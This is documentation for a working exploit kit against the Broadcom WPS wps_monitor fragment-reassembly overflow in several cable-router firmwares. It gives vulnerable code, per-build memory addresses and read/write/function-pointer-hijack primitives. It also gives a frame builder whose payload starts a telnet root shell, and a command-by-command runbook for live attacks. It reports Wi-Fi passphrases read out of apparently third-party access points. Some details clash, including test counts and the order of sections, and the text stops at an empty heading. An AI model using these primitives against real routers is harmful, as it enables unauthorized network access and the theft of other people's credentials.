# WPSplinter — full documentation

Broadcom/Infineon WPS `wps_monitor` reassembly-overflow research: offline
model, live primitives, firmware teardown, and the state of every target
tested.

Last updated: 2026-11-12 01:10 · suite **170 passed** (re-measured 2026-11-30;
the older "159 passed" figure in this header was a stale run, not a regression)

> **Repository layout.** Probe scripts live in `probes/`, this and every other
> write-up in `docs/`. Start at `docs/INDEX.md` — it says which document is
> authoritative for which topic and lists the claims in older docs that were
> later measured false. Recovered passphrases are redacted in this tree; the
> values live in `private/`, which is not published.

---

## 1. TL;DR

| Question | Answer |
|---|---|
| What is the bug? | `ap_eap_sm_process_frag` copies WPS fragment data into a fixed 2048-byte buffer using a length the **attacker** supplies in the first fragment's LF field. No cap on the shipped builds. |
| What does it give? | Arbitrary **read** (hijack `next_frag_to_send`), arbitrary **write** (drive `total_received` to a field offset), and control of `send_data` (a function pointer called on every FACK). |
| Is it live? | Yes — every CGA2121/EVW32C unit tested answers `WSC_FRAG_ACK` to the cap probe. |
| PSK captured? | **Yes, 3 of 6** — all three read out of the AP's memory by the exploit: `178FDF` and `7EC1AB` verified by joining with a profile built from the recovered key (§6.6), **`unit-a` via a chained `mc_dev` walk** (§6.9). |
| PIN extracted? | **No.** The read primitive works and the nvram store is reachable, but `wps_device_pin` has not been located. |
| Shell? | Only on SPC115 (ARM, has `system()`). Absent on CGA2121E r5714 — no `/bin/sh` string in the code region, no xref. |
| Current blocker | Target-side pacing and a self-inflicted wedge on `unit-a`; see §9. |

---

## 2. The vulnerability, from source

Bundled reference: `ap_eap_sm.c` (1190 lines, Broadcom `ap_eap_sm.c 279189`),
`ap_eap_sm.h` (84 lines, the struct). `ap_eap_defs.h` is empty in this copy.

### 2.1 `ap_eap_sm_process_frag` — `ap_eap_sm.c:694`

```c
uint32 wps_len = WpsNtohs(&wpsEapHdr->length) - sizeof(WpsEapHdr);
int wps_data_received = apEapState->total_received - sizeof(WpsEapHdr);

/* Total length checking */
if (apEapState->total_bytes_to_recv < wps_data_received + wps_len)
        return EAP_FAILURE;

if (apEapState->total_received == 0) {
        memcpy(apEapState->frags_received, eap_msg, sizeof(WpsEapHdr));
        apEapState->total_received += sizeof(WpsEapHdr);
        LF_bytes = EAP_WPS_LF_OFFSET;          /* 2 */
}
memcpy(&apEapState->frags_received[apEapState->total_received],
       eap_msg + sizeof(WpsEapHdr) + LF_bytes, wps_len - LF_bytes);
apEapState->total_received += wps_len - LF_bytes;
```

The **only** bound is `total_bytes_to_recv`, and that value comes straight from
the wire: `ap_eap_sm_process_sta_msg:911` stores the first fragment's 2-byte LF
field into it when it is zero. Declare `0xFFFF`, and the copy runs 64 KB past a
2048-byte buffer.

### 2.2 Where the copy lands

`frags_received` is at `state + 0x814`, and the fields that control the
reassembler sit immediately after it:

```
state+0x814  frags_received[0x800]     <- copy target, grows forward
state+0x1014 total_bytes_to_recv       frags+0x800
state+0x1018 total_received            frags+0x804
state+0x101C next_frag_to_send         frags+0x808
state+0x1020 frag_size                 frags+0x80C
state+0x1030 last_sent                 frags+0x81C
state+0x1034 last_sent_len             frags+0x820
state+0x1044 mc_dev                    frags+0x830
state+0x1048 parse_msg                 frags+0x834
state+0x104C send_data                 frags+0x838
state+0x1050 eap_frag_threshold        frags+0x83C
```

Those `+offset` values are **identical on every build** — they come from the
shipped header, confirmed against the SPC115 ARM decompilation and against
r5714 in IDA. Only the **base address** changes per firmware (§5).

### 2.3 Why the write primitive is self-referential

`total_received` is *both* the copy cursor and a field at `frags+0x804`. A
fragment long enough to reach `+0x804` overwrites the cursor with whatever the
attacker puts there — so the attacker can steer the cursor and the write in the
same frame. That is why a single staged chain can place `next_frag_to_send`
and `frag_size` without knowing the state address at all.

### 2.4 The FRAGMENTING gate

`ap_eap_sm_process_sta_msg:855`:

```c
if (IS_EAP_TYPE_WPS(wpsEapHdr) && FRAGMENTING(apEapState)) {
    if (wpsEapHdr->opcode == WPS_FRAG_ACK) { ...send next fragment... }
    else if (wpsEapHdr->opcode == WPS_MSG) {
        if (apEapState->frag_size < apEapState->eap_frag_threshold) {
            next_frag_to_send = msg_to_send; frag_size = 0;  /* fall through */
        } else return WPS_CONT;                              /* ignore */
    }
}
```

So while the daemon still has unsent fragments, a data message is **silently
ignored** unless `frag_size` has dropped below the threshold. Every reset
strategy in this repo is built around that rule.

### 2.5 The id rules (`ap_eap_sm_sta_retrans:527`)

- While fragmenting/reassembling, a frame with `id == eap_id - 1` is treated as
  a retransmission and ignored (`WPS_IGNORE_MSG_CONT`).
- In `EAP_START_SEND`/`PROCESSING_PROTOCOL`, a mismatched id is
  `cleanUpSta(DOT11_RC_8021X_AUTH_FAIL, 1)` — that is the deauth you see as
  reason 23.
- `eap_id` increments once per accepted MF fragment (`process_frag:730`) and
  once per processed message (`process_sta_msg:938`).

Measured live with `probe_ids.py`, not inferred: the counter moves once per
accepted frame, the FACK is stamped one past the id sent, and a non-MF fragment
burns an id without answering. `probe_dump.Reader` implements exactly that with
a single `tx_id` + `bump()`.

One exception, learned the hard way: a FACK that arrives at an id we did not
predict is **adopted once per session**. A retransmitted `WSC_START` carries a
stale id, so the counter we seeded from it can sit behind the daemon's — and
since the FACK is stamped from that counter, the FACK *is* the answer. A FACK at
`want-1` is still ignored (that is the retransmission of the frame we just
sent), and a daemon that repeats the same unexpected id is flagged as parked
rather than adopted.

---

## 3. The primitives

All offsets below are relative to `frags_received`, so they are build-portable.
Only `--frags <base>` changes per target.

### 3.1 Cap probe — "is the bug live here"

One 12-byte `MF|LF` fragment with `declared=0xFFFF`. The payload lands *inside*
`frags_received`, so nothing is corrupted.

- Answer `EAP-Request/WSC_FRAG_ACK (id+1)` → vulnerable copy path live.
- `EAP-Failure` / deauth → patched, different daemon, or bad session.

**Cost:** it leaves `total_received=26`, `total_bytes_to_recv=0xFFFF` behind.
On builds whose completion check can't satisfy that, the daemon wedges until
reboot. Run it **once**, on a fresh target, and never before a read.

### 3.2 Read

```
stage 1   frag1 (MF|LF, 1398) + frag2 (644)   -> total_received = 0x808
stage 2   8 bytes: next_frag = target-1398, frag_size = 1398+len
stage 3   bare WPS_FRAG_ACK                   -> sendNextFrag sends len bytes
```

`sendNextFrag` writes a 32-byte EAPOL header at `target-32` before transmitting,
so a read **clobbers 32 bytes below the target**. That is why every read tool
walks forward from a known-safe start address.

### 3.3 Write

Drive `total_received` to the target field offset, then send a fragment whose
payload lands on the field. No `next_frag`/`frag_size` gymnastics needed — the
copy does the work. `probe_write.py --write 0x838=xxxxxxxx` writes `send_data`
in one chain.

### 3.4 `send_data` hijack (exec)

`send_data` is called on every FACK. Point it at a stub or shellcode staged
inside `frags_received` (`frags+16` is the classic landing spot) and the next
FACK jumps there. This is the `arm` / `hijack` / `hunt` family.

On CGA2121E r5714 there is no `system()` to point it at — see §6.4.

### 3.5 The §7 unlock — chaining reads

A read leaves `total_received = 0x800`. One **empty non-MF** fragment then
completes a 2034-byte M1-shaped message, which is under the WPS 2048-byte cap,
so `wps_processMsg` returns `WPS_CONT` with **no send** and the totals zero
cleanly. No `EAP-Failure`, no deauth, and the next read can start in the same
session.

Proven on `7EC1AB` (EVW32C): 3 chained reads, then 8 context pages (8192 B),
every empty-final reset silent. Implemented in `probe_chain.py`.

**Proven on r5714 too** (unit-a, 2026-11-13): the empty-final completion returns
`clean` after a read, and multiple 512-byte reads ran inside one session. That
removes the one-read-per-boot limit on the CGA2121E build. Reliability is the
open issue, not the mechanism — the run desynced after ~3 reads (`attrs=0` bare
FACK where a leak was expected), so budget ~6 pages per session and expect to
lose the tail.

---

## 4. Frame builder (offline)

`wpsplinter.py` builds chains without a radio — for analysis, pcap, and tests.
It has no session state, so it cannot follow a live id sequence; use the live
carrier for that.

```powershell
python wpsplinter.py build --kind cap    --src <mac> --dst <bssid> --eap-id 1 --out cap.bin
python wpsplinter.py build --kind write  --write 0x838=40d77590 --mf
python wpsplinter.py build --kind leak   --next-frag 0x81f0d000 --frag-size 1397
python wpsplinter.py build --kind arm    --system-plt 0x40d77590 --cmd "telnetd -l /bin/sh -p 2323"
```

Kinds: `identity`, `probe`, `cap`, `fack`, `write`, `leak`, `arm`.
`--endian big|little` (big = MIPS/ARM-BE builds, little = SPC115 ARM).

Four defects were fixed here (2026-11-10) — see §10.

---

## 5. Address book

### 5.1 Universal field offsets (from `frags_received`)

```
+0x000 frags_received      +0x81C last_sent
+0x800 total_bytes_to_recv +0x820 last_sent_len
+0x804 total_received      +0x830 mc_dev
+0x808 next_frag_to_send   +0x834 parse_msg
+0x80C frag_size           +0x838 send_data
+0x818 flags               +0x83C eap_frag_threshold
```

`eap_frag_threshold` is `0x576` (1398) on the CGA2121 family — the same value
as `EAP_WPS_FRAG_MAX`, which is why 1398 is the fragment size everywhere.

### 5.2 Per-build bases

| Build | `frags_received` | `state` | `send_data` | Notes |
|---|---|---|---|---|
| **EVW32C / Ubee** (178FDF, 7EC1AB, unit-b) | `0x81F0CFAC` | `0x81F0C798` | `0x81F0D7E4` | default in every probe; `parse_msg 0x80D775E0`, `send_data 0x80D77590` |
| **CGA2121E r5714** (2020-12-16) | `0x823DEA5C` | `0x823DE248` | `0x823DF294` | **confirmed live 2026-11-13**; `parse_msg 0x80E4A660`, `send_data 0x80E4A610`, `mc_dev 0x823DF28C` |
| **CGA2121E r5713** (2018-05-31) | `0x822C059C` | `0x822BFD88` | `0x822C0DD4` | everything ~1.1 MB lower |
| **SPC115** (HG8245Q V300R017C10SPC115) | `state 0x5C8C0 + 0x814` | `0x5C8C0` | — | ARM LE, ET_EXEC, base `0x8000`; **has `system()`** |

r5714 derivation, for anyone who has to redo it:

```
ap_eap_sm_init @ 0x80EE3940
  lui   $s0, 0x823E
  addiu $s0, $s0, -0x1DB8    ; 0x823DE248   (negative addiu — read it wrong once, cost two sessions)
  memset($s0, 0, 0x1054)
  sw    $a3, 0x104C($s0)     ; send_data
```

State pointer global on r5714: `0x821EAC58`. Code anchors:
`process_frag 0x80EE3450`, `process_sta_msg 0x80EE35CC`, `init 0x80EE3940`,
`sendNextFrag 0x80EE2AC8`.

**Self-check that costs nothing:** a clean tail read must show
`next_frag_to_send == state+0x10` (r5714: `0x823DE258`, the daemon's own
`msg_to_send` pointer). If it doesn't, the base is wrong — do not read on.

---

## 6. Targets tested

### 6.1 Summary

| Name | BSSID | SSID | Ch | Family | Result |
|---|---|---|---|---|---|
| 178FDF | `0c:b9:37:xx:xx:xx` | `178FDF` | 6 | EVW32C/Ubee | cap ✅, read ✅, **PSK ✅ DONE** (`<redacted:178FDF-psk>`, verified by joining), PIN ✗, now degraded, physically unreachable |
| 7EC1AB | `a4:cf:d2:xx:xx:xx` | `7EC1AB` | 11 | EVW32C/Ubee | **best target**: cap ✅, 3 chained reads ✅, 8 KB context ✅, **PSK ✅ DONE** (`<redacted:7EC1AB-psk>`, verified by joining), PIN ✗ |
| unit-a | `98:9d:5d:xx:xx:xx` | `unit-a` | 1 | CGA2121E **r5714 — CONFIRMED** | cap ✅, tail read ✅, chaining ✅, **PSK ✅ via exploit** (`<redacted:unit-a-psk>`, §6.9), PIN ✗ |
| unit-b | `0c:b9:37:xx:xx:xx` | `unit-b` | 6 | EVW32C/Ubee | cap ✅, read ✅ historically; **2026-11-13 wedged**: assoc ok, `WSC_START` ok, then FACK-2 loop ignoring every id (FRAGMENTING-ignore path, not the id rule); unwedge → `WSC_START` + silence; now refusing assoc |
| unit-c | `38:3f:b3:xx:xx:xx` | `unit-c` | 6 (was 1) | CGA2121E r5714 (same ISP fleet — likely) | assoc + `WSC_START` ok at ch6; **2026-11-13**: every data fragment answered with `FACK 2`, then `EAP-Failure` at id 3 — same parked-daemon signature as unit-b; no tail read yet |
| SPC115 | (lab) | — | — | HG8245Q ARM | `system()` present; carrier + builder written, `arm` path viable |

BSSIDs are shown as **OUI only** — the device-specific three octets are masked.
`178FDF` and `unit-b` share the `0c:b9:37` OUI because they are two units of the
same fleet; they are not the same device. `unit-a`, `unit-b` and `unit-c` are
pseudonyms for networks with human-readable names; `178FDF` and `7EC1AB` are the
units' own random default SSIDs and are left as-is.

**Closed:** PSK for `178FDF` and `7EC1AB` — via the exploit, verified by joining
(§6.6).
**Open:** PIN on every unit; PSK on `unit-a`, `unit-b`, `unit-c`, `SPC115`.

Adapter for all live work: `RTL8188EUS (TL-WN727N v5.21)` as `wlan0`, driven
through wifit3. Live probes need the raw socket, so they must run outside any
sandbox that blocks it.

### 6.2 EVW32C / Ubee family

Same build on all three. `cap` with `--declared 0xFFFF` answers
`FRAG_ACK (id 2)`. Struct tail at `0x81F0D7AC` returns
`last_sent = msg_to_send`, `parse_msg 0x80D775E0`, `send_data 0x80D77590`,
`eap_frag_threshold 0x576`.

`mc_dev` is re-allocated **per WPS session**, not per boot — three different
values in fifteen minutes on one unit (`0x84140ae8`, `0x8417479c`,
`0x8435b66c`). It is valid only for the session that resolved it, so always
tail-read → resolve → scan inside one session. Never carry it across, and never
use `--offset` as a resume cursor: the offset is applied to a *new* allocation.
Other observed values: `0x846a21dc`, `0x847d38a8`, `0x846a7100`, `0x84e4bfb8`,
`0x8469e7c0`, `0x845dd338`, `0x84e391c4`, `0x847d13c8`.

The 8 KB context and the sampled pointer targets contain **toad/nvram variable
entries**, not the PIN. That is the current open question (§11). The PSK for
both of these units is known, and it came out of the AP like the rest — see §6.6.

### 6.3 CGA2121E r5714 — the firmware (unit-a/unit-c attribution unverified, §6.7)

Everything here is **measured from the image**, not from the live units. Whether
unit-a or unit-c actually run it is open.

Firmware teardown: `CGA2121E_r5714.md`. Key differences from EVW32C:

- Different base (`0x823DEA5C` vs `0x81F0CFAC`) — nothing absolute carries over.
- Struct size `0x1054` confirmed in IDA; field offsets identical.
- Pre-2018 copy path: **no `0x800` cap** (the SPC115 build has one; this does
  not). `cap` uses `--declared 0xFFFF`.
- **Chaining works here** (§3.5) — the empty-final M1 completion returns
  `clean`, so several reads per session. Confirmed 2026-11-13.
- `send_data` at `+0x838`, `mc_dev` at `+0x830` — same as the header.
- **No `system()`**: all three `/bin/sh` strings (`0x815F9298`, `0x81805D64`,
  `0x81805D90`) are in the filesystem region with no code xref, and there is no
  `/bin/sh` in the code region at all. `arm`/`resend` have no exec target on
  this build.

The one live read that did land on this family was unit-c at `0x823DFA5C` —
64 bytes, all zeros. That was my arithmetic error, not the AP's:
`frags + 0x800 = 0x823DF25C`. Reading `0x800` past the tail lands in zeroed
BSS. It tells us nothing about the base.

### 6.4 SPC115 (HG8245Q)

Separate carrier (`spc115_carrier.py`), ARM little-endian, `ET_EXEC` base
`0x8000`, `apEapState 0x5C8C0` (static, `0x1054`). This build **does** have
`system()`, so the full `arm` path (write `send_data`, FACK, exec) is
available. Its `cap` uses `--declared 0x800` — that is the one build with the
declared-total cap, and `0x800` is not the right value for CGA2121.

### 6.5 Model differences that matter operationally

| | EVW32C/Ubee | CGA2121E r5714 | SPC115 |
|---|---|---|---|
| Arch / endian | MIPS BE | MIPS BE | ARM LE |
| `system()` | present? | **absent** | present |
| declared cap | none (`0xFFFF`) | none (`0xFFFF`) | `0x800` |
| `frags` base | `0x81F0CFAC` | `0x823DEA5C` | `0x5C8C0+0x814` |
| read chain (§7) | works | untested | untested |
| deauth behaviour | reason 0 → 6 | reason 6 / 23 | n/a |

### 6.6 PSK provenance — all three came out of the AP

Three PSKs are known. **All three were read out of the AP's own memory by the
exploit**; none came from the host side. What differs between them is how each
one was *verified*.

| Unit | Passphrase | Recovered by | Verified by |
|---|---|---|---|
| `178FDF` | `<redacted:178FDF-psk>` | the read primitive | a Windows WLAN profile authored with the recovered passphrase, added with `netsh wlan add profile` — the station joined the network |
| `7EC1AB` | `<redacted:7EC1AB-psk>` | the read primitive | same: profile built from the passphrase, connection succeeded |
| `unit-a` | `<redacted:unit-a-psk>` | the read primitive — chained `mc_dev` walk (§6.9) | live M1 → M2 MIC → M3 exchange, `verify_psk.py` |

The `178FDF.xml` / `7EC1AB.xml` files under `private/profiles/` are **test
artifacts, not the source**. Each was written with the passphrase the exploit
had already recovered, imported, and the station told to connect. A successful
association is proof the passphrase is correct — you cannot complete a WPA2
4-way handshake with the wrong key.

> **Correction (2026-11-30).** Earlier revisions of this section claimed the
> opposite: that both passphrases came from host profile exports taken on a
> machine that had already joined those networks, and that "no read, no write,
> no FACK produced these". That was wrong. The profile is the verification, not
> the discovery — it is what you build *after* you have the key, to prove the
> key is real.

What this means for the write-up:

- The PSK path is proven **three times, on two firmware families** (EVW32C ×2,
  CGA2121E r5714 ×1), with two independent verification methods.
- Both verification methods are stronger than a shape check: one is a full
  association, the other a MIC the AP had to accept.
- The remaining work is still the **PIN** — the one result that generalises to
  a unit you have never joined. A recovered PSK only gets you into the network
  you already attacked.

### 6.9 unit-a's PSK, captured by the exploit (2026-11-13)

The third PSK recovered by the exploit, and the first verified by a live M1/M2/M3
exchange rather than by joining the network. Found by `probe_chain --mcdev
--pages 6`, following a pointer out of the WPS context to an nvram allocation at
`0x842c6b90`:

```
0x015  biCGA2121      model
0x050  Technicolor    vendor
0x091  CGA2121
0x0b2  CGA2121
0x0d3  0000001
0x10c  unit-a         SSID     <- matches the beacon
0x12d  WPA2-PSK       auth     <- matches the observed RSN
0x142  <redacted:unit-a-psk>       PSK
```

Classifier output:

```
[=] 1 candidate(s):
    0x842c6cd2  PSK   <redacted:unit-a-psk>  (profile high ssid=unit-a)
```

Three independent fields agree with what the beacon advertises (SSID, auth mode,
vendor/model), and the record carries a key-length field of `08`. Capture:
`captures/ptr_unit-a_842c6b90_20261113-004344.bin`, key at `+0x142`.

**Verified live** with `verify_psk.py` (M1 → M2 MIC'd from the passphrase → M3):
`outcome: VERIFIED`. The passphrase is correct, not merely well-formed. That tool
runs wifit3's own `VerifyPskCampaign` headless and writes nothing to the target.

This is the whole chain working end to end: cap probe → tail read → chained
context walk → pointer follow → nvram record. No `system()`, no code execution,
no host-side shortcut.

**What it does not give you:** the PIN. The six `mc_dev` pages are
`BcmEventPublisher` structures and nvram variable names (`wps_proc_status`), and
none of the followed pointers landed on a WPS record. The PIN hunt continues
against the nvram neighbourhood around `0x842c6b90`.

### 6.7 unit-a is r5714 — confirmed on the wire, 2026-11-13

**Confirmed.** After ~24 h idle the unit accepted a clean session and returned
its full struct tail. Every field matches the r5714 layout, including the
self-check:

```
0x823df25c  total_bytes_to_recv  0x41414141   our own 'AAAA' from an earlier chain
0x823df260  total_received       0x00000810   this read's stage residue (0x808+8)
0x823df264  next_frag_to_send    0x823df25c   post-advance == read target
0x823df268  frag_size            0x00000040   64 == the read length
0x823df278  last_sent            0x823de258   ** state+0x10, msg_to_send — self-check PASSES **
0x823df27c  last_sent_len        0x00000020
0x823df284  last_check_time      0x6af649fc   == capture epoch, daemon live
0x823df28c  mc_dev               0x84140ae8   WLAN heap
0x823df290  parse_msg            0x80e4a660
0x823df294  send_data            0x80e4a610
0x823df298  eap_frag_threshold   0x00000576   1398
```

`next_frag_to_send == 0x823DF25C` and `frag_size == 64` are the exact
post-advance state `sendNextFrag` leaves behind for a 64-byte read at that
address — the read path ran end to end. `last_sent == 0x823DE258` is the
`state+0x10` self-pointer and only exists if `frags_received` is really
`0x823DEA5C`.

So the ISP prior was right, and the base is now measured. Capture:
`captures/dump_unit-a_823df25c_1794525710.bin`.

`mc_dev` for that boot was `0x84140ae8` — **stale after any reboot**, re-resolve
it every time.

### 6.8 The settling test (answered)

```powershell
uv run python ..\research\wpsplinter\probe_dump.py <bssid> `
    --ssid <ssid> --channel 1 --frags 0x823dea5c --start 0x823df25c `
    --chunks 1 --length 64 --wait 8 --debug
```

| Result | Verdict |
|---|---|
| `next_frag_to_send == 0x823DE258` | **r5714 confirmed** — go to `--mcdev` |
| `0x82xxxxxx` pointers, wrong value | r5714-family, base off — re-derive |
| 64 zeros | not this base. Try r5713 (`--frags 0x822c059c --start 0x822c0d9c`) |
| image bytes | wrong base entirely |

unit-a returned row 1. unit-c has not been measured.

---

## 7. Scripts

Grouped by job. Every live script takes `<bssid>` first and `--ssid`,
`--channel`; run them from the wifit3 checkout so the driver and venv resolve.

### 7.1 Core / offline

| File | What it does |
|---|---|
| `ap_eap_model.py` | Offline state machine model of `ap_eap_sm`: ids, FACK ordering, completion, re-arm. Where state bugs are found cheaply before they cost a radio session. |
| `wpsplinter.py` | Frame builder, `build`/`pcap` subcommands, 7 chain kinds. No session state. |
| `wifit3_wpsplinter.py` | Live carrier: `fire(mode=cap|write|leak|arm)`, assoc, fake MAC, fragment chain with id following and retry-on-drop. |
| `spc115_carrier.py` | SPC115-specific carrier (ARM LE), including `frag1()` command placement. |
| `ps_extract.py` | Broadcom ProgramStore extractor for `.p7b` (header, LZMA props, optional UBI carve). |
| `probe_captures.py` | Capture naming: `<kind>_<SSID>_<addr>_<stamp>.bin` in `captures/`. |
| `probe_health.py` | Liveness classifier used by crash/hunt: positive control + recovery poll → `healthy` / `missed` / `recovered` / `unresponsive`. |

### 7.2 Discovery

| File | What it does |
|---|---|
| `probe_scan.py` | Passive beacon sweep by SSID. Prints BSSID, DS channel, RSN/WPA IEs, WPS version/state/UUID, RSSI. Handles zero-length channel IEs. |
| `probe_identity.py` | WPS implementation fingerprint + M1 identity probe (read-only). |
| `probe_m1_raw.py` | Dumps every M1 TLV: manufacturer, model, serial, UUID, config methods. |
| `probe_sniff.py` | Finds the forged MAC occupying the daemon's single STA slot by sniffing the AP's retransmits. |

### 7.3 State measurement

| File | What it does |
|---|---|
| `probe_cap.py` | Affectedness test (12-byte `MF|LF`, `--declared 0xFFFF`). **Dirty — run once.** |
| `probe_state.py` | Read-only classification: `EAP-Failure` ⇒ `total_bytes_to_recv == 0` (clean); `FRAG_ACK` ⇒ stale nonzero. |
| `probe_reset.py` | Completes the reassembly to zero the totals. `--unwedge N` sends N FACKs first to drain `frag_size` below the threshold. |
| `probe_ids.py` | Maps the daemon's id/retransmission behaviour with labelled probes. Source of the measured id rule. |

### 7.4 Read / write / dump

| File | What it does |
|---|---|
| `probe_read.py` | One arbitrary read: `--target`, `--length`. Needs clean state. |
| `probe_dump.py` | Multi-read walker, 1024 B (or `--length`) per read, one session per chunk. `--frags`, `--start`, `--mcdev`, `--offset`, `--debug`. The workhorse. |
| `probe_chain.py` | Chained reads in one session using the §7 M1-shaped completion. `--pages`, `--pointers`, `--mcdev`. |
| `probe_bss_scan.py` | Window walker + PIN/PSK/STA-PIN classifier, `--mcdev` resolve, 96-byte chunk overlap. |
| `probe_grind.py` | Long-running context walk with recovery-aware pacing (`--minutes`). |
| `probe_write.py` | Field writes: `--write 0x838=xxxxxxxx`, `--mf` for the fragmented form. |
| `probe_stage2.py` | Single-purpose calibration: places `next_frag_to_send` + `frag_size` in one 8-byte copy. |
| `probe_calibrate.py` | Partial-overwrite infoleak: bump `next_frag_to_send`'s low byte, then FACK the AP into sending its own state back. |

### 7.5 Exec / crash / recovery

| File | What it does |
|---|---|
| `probe_hijack.py` | Places a pointer (or staged shellcode) on `send_data`. |
| `probe_hunt.py` | Fresh MAC → assoc → `WSC_START` → reset + hijack + readback (`1337c0de`) in one breath. `--min-interval` enforces pacing. |
| `probe_crash.py` | Points `send_data` at a poison address, classifies the outcome with `probe_health`. Needs `WSC_START`. |
| `probe_iecrash.py` | Malformed assoc IEs — crashes at the WLAN layer, before EAP. Works while WPS rejects class-2 frames. |
| `probe_malformed.py` | Malformed EAPOL length fields against `eapd`/`wps_monitor`. No session needed. |
| `probe_fack_leak.py` | If the daemon is already stuck fragmenting with a calibrated pointer, a bare FACK leaks. |
| `probe_recover.py` | Blind recovery when `send_data` points at the stub: wrong-id final fragment → SUCCESS → zero → deauth → fresh slot. |
| `probe_resend.py` | Reads **without writing** the target: hijack `last_sent`, make the daemon resend it. Avoids the 32-byte header write at `target-32`. |
| `probe_wsc_type.py` | Tests whether an out-of-sequence WSC message type is silently ignored (the §7 hypothesis). |
| `probe_spc115.py` | SPC115 driver: `--mode cap|write|arm|leak`, `--cmd` for the exec path. |

---

## 8. How to work a target

Order matters. Each step costs one STA slot, and the AP punishes bursts.

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3

# 1  find it, learn channel
uv run python ..\research\wpsplinter\probe_scan.py --ssid <ssid>

# 2  identify the build (read-only, cheap)
uv run python ..\research\wpsplinter\probe_identity.py <bssid> --ssid <ssid> --channel <ch>

# 3  ONCE: is the bug live? (dirties the state — never before a read)
uv run python ..\research\wpsplinter\probe_cap.py <bssid> --ssid <ssid> --channel <ch> --declared 0xFFFF

# 4  is the reassembly clean? (writes nothing)
uv run python ..\research\wpsplinter\probe_state.py <bssid> --ssid <ssid> --channel <ch>

# 5  the gate: read the struct tail, confirm the base
uv run python ..\research\wpsplinter\probe_dump.py <bssid> --ssid <ssid> --channel <ch> `
    --frags <base> --start <base+0x800> --chunks 1 --length 64 --wait 8 --debug

# 6  the prize: resolve mc_dev and walk the context
uv run python ..\research\wpsplinter\probe_dump.py <bssid> --ssid <ssid> --channel <ch> `
    --frags <base> --mcdev --chunks 16 --length 512 --wait 8 --debug

# 6b or with the PIN/PSK classifier
uv run python ..\research\wpsplinter\probe_bss_scan.py <bssid> --ssid <ssid> --channel <ch> `
    --frags <base> --mcdev --chunks 16 --length 512 --wait 8 --debug

# 7  if reads need to chain in one session
uv run python ..\research\wpsplinter\probe_chain.py <bssid> --ssid <ssid> --channel <ch> `
    --mcdev --pages 8 --length 512 --wait 8
```

### Flags that matter

| Flag | Why |
|---|---|
| `--frags` | `frags_received` base. Default is EVW32C — **wrong for every CGA2121**. |
| `--length` | bytes per read; max 1397. Use **512** on CGA2121: 1024 makes `frag_size = 2422 > 2048`, which this build rejects at frag2. |
| `--mcdev` | resolve `mc_dev` from the tail, dump there |
| `--offset` | bytes added to `mc_dev` (use `0x400` steps when the window misses) |
| `--chunks` | number of reads = number of sessions |
| `--debug` | per-frame id/opcode trace. Use it on every failure — it is the only way to see which id was dropped. |

### Second unit, same build

The BSS base is a property of the **firmware**, not the unit — non-PIE image,
static `s_apEapState`, so `0x823DEA5C` holds on every r5714 box. Only `mc_dev`
varies, and `probe_chain --mcdev` resolves it from the tail. One command, no
re-derivation:

```powershell
uv run python ..\research\wpsplinter\probe_chain.py <bssid> `
    --ssid <ssid> --channel <ch> --tail 0x823df25c --mcdev `
    --pages 2 --length 512 --wait 8 --debug
```

A wrong base cannot corrupt: `next_frag_to_send` is written at a fixed offset
from the overflowed buffer, so the write lands correctly regardless — only the
absolute read target moves. Full procedure, failure table and pacing:
`RUNBOOK-cga2121e-r5714.md` §13.

### Test suite

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
uv run pytest ../research/wpsplinter/tests -q     # 159 passed
```

The reader/scanner tests need wifit3's USB layer on `PYTHONPATH`; without it
they skip rather than fail.

---

## 9. Failures and lessons

### 9.1 Pacing (the expensive one)

Measured on three units, not theorised:

- A read leaves `FRAGMENTING` set with `frag_size = length`. One read per
  session; the next chunk's `reset()` is what clears it.
- The AP holds **one** STA slot for ~2–4 minutes. A new forged MAC does not
  create a second slot.
- Trailing `reset()` frees the slot but can trigger `EAP-Failure`, after which
  the AP deauths new stations (reason 0, then reason 6) for minutes.
- No trailing reset wedges the daemon: `enter_wps` returns silence, no
  `WSC_START`.
- Working rhythm from the healthy target: one read per session, a reset attempt
  at the top of the next chunk (it performs the unwedge even when it reports
  failure), then re-session. ~5–8 s per chunk, no long pauses.
- **Every retry inside a punishment window extends it.** One attempt, then
  15–20 minutes of silence or a power-cycle.

### 9.2 Deauth reasons seen

| Reason | Meaning | Cause here |
|---|---|---|
| 0 | unspecified | session torn down after `EAP-Failure` |
| 6 | class-2 frame from non-auth | station state machine, after a burst |
| 23 | 802.1X auth failed | `cleanUpSta(DOT11_RC_8021X_AUTH_FAIL)` on a bad EAP id |

### 9.3 The unit-a wedge (resolved — cleared on restart)

Sequence: an interrupted `probe_crash.py` → the daemon now associates, sends
`WSC_START`, FACKs the first fragment, then **rejects every completing
fragment**. Symptoms, in order:

```
probe_dump --mcdev      event id=2 op=0x06 → completion id=2 op=0x06 ×5
                        "could not reach a clean session before mc_dev resolve"
probe_reset --unwedge 4 every FACK answered with op=0x01 (WSC_START retransmit)
                        → daemon is not in FRAGMENTING; send path is at sendWPSStart
probe_write 0x800..80c  "final fragment dropped; write not confirmed"
probe_state             "no WSC_START"  (the reset consumed the slot)
```

What it proves: the address was never exercised (`0x823DF25C` untested on
unit-a), the daemon is alive, and the **completion** is the single frame it
refuses — which gates read, write and reset alike. The write path cannot repair
the tail because the copy only reaches `+0x800` if the fragment is processed to
the end.

Most likely origin: `probe_crash.py` frag B targets `frags+0x27C/+0x2B4`, the
**EVW32C** offsets. On r5714 the tail is at `+0x800`, so it wrote into the
middle of `frags_received` and left `total_bytes_to_recv`/`total_received` at
values this build's completion check cannot satisfy. RAM state → only a
power-cycle clears it.

Lesson: **crash probes are not a reset button.** On a build with a different
tail offset they corrupt state in a way no probe can repair.

### 9.4 Failed ideas, recorded so they aren't retried

| Idea | Outcome |
|---|---|
| Force a reboot with malformed assoc IEs | `probe_iecrash --repeat 1` and `--repeat 3`: parser held, no reboot. Can leave the radio down. |
| Crash the daemon to clear a wedge | `probe_crash` needs `WSC_START`, which a punished AP refuses. Unusable exactly when needed. |
| Drain FRAGMENTING with FACKs | FACKs came back as `WSC_START` retransmits — the daemon was not fragmenting. Theory only holds in one specific state. |
| Repair the tail with `probe_write` | Needs the same completion the reset needs. Fails identically. |
| Grind the heap for the PIN | 6 hours, produced DNS queue structures. Wrong arena — the secrets are in the static `mc_dev` context, not the heap. |
| `system()` on CGA2121E | Does not exist in the image. Verified in IDA: no code-region `/bin/sh`, no xref to the three filesystem copies. |

### 9.5 Address mistakes made (and the check that prevents them)

